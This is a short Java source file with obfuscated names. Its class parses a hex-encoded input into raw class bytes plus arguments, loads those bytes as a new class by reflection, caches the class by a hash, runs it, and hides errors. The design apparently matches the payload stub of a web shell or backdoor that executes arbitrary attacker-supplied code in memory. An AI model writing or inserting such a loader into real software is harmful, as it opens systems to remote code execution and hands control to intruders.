import java.util.*;
import java.util.concurrent.*;
public class Ae implements Callable<String>{
static final Map<String,Class<?>> CC=new ConcurrentHashMap<String,Class<?>>();
String p,w;Object ld;
public Ae(String p,String w,Object ld){this.p=p;this.w=w;this.ld=ld;}
static int U16(byte[] b,int o){return((b[o]&255)<<8)|(b[o+1]&255);}
static int U32(byte[] b,int o){return((b[o]&255)<<24)|((b[o+1]&255)<<16)|((b[o+2]&255)<<8)|(b[o+3]&255);}
static String HX(byte[] b,int o,int n){StringBuilder s=new StringBuilder();for(int i=0;i<n;i++){int v=b[o+i]&255;if(v<16)s.append('0');s.append(Integer.toHexString(v));}return s.toString();}
static byte[] HB(String s){int n=s.length()/2;byte[] b=new byte[n];for(int i=0;i<n;i++){b[i]=(byte)((Character.digit(s.charAt(i*2),16)<<4)|Character.digit(s.charAt(i*2+1),16));}return b;}
public String call(){
try{
byte[] q=HB(p);byte[] b=Arrays.copyOfRange(q,1,q.length);
int o=6;
String hx=HX(b,o,32);o+=32;
int cl=U32(b,o);o+=4;
byte[] cb=null;
if(cl>0){if(cl>1048576)return "";cb=Arrays.copyOfRange(b,o,o+cl);o+=cl;}
int n=U16(b,o);o+=2;
if(n>64)return "";
String[] A=new String[n];
for(int i=0;i<n;i++){int ln=U32(b,o);o+=4;if(ln>8388608||o+ln>b.length)return "";A[i]=new String(b,o,ln,"UTF-8");o+=ln;}
Class<?> c=CC.get(hx);
if(c==null){
if(cb==null||ld==null)return "";
c=(Class<?>)ld.getClass().getMethod("apply",byte[].class).invoke(ld,new Object[]{cb});
if(CC.size()>128)CC.clear();
CC.put(hx,c);
}
Object inst=c.getConstructors()[0].newInstance((Object)A);
try{java.lang.reflect.Field wf=c.getField("W");wf.set(inst,w);}catch(Throwable e){}
return ((Callable<String>)inst).call();
}catch(Throwable t){return "ERR:"+t;}
}
}
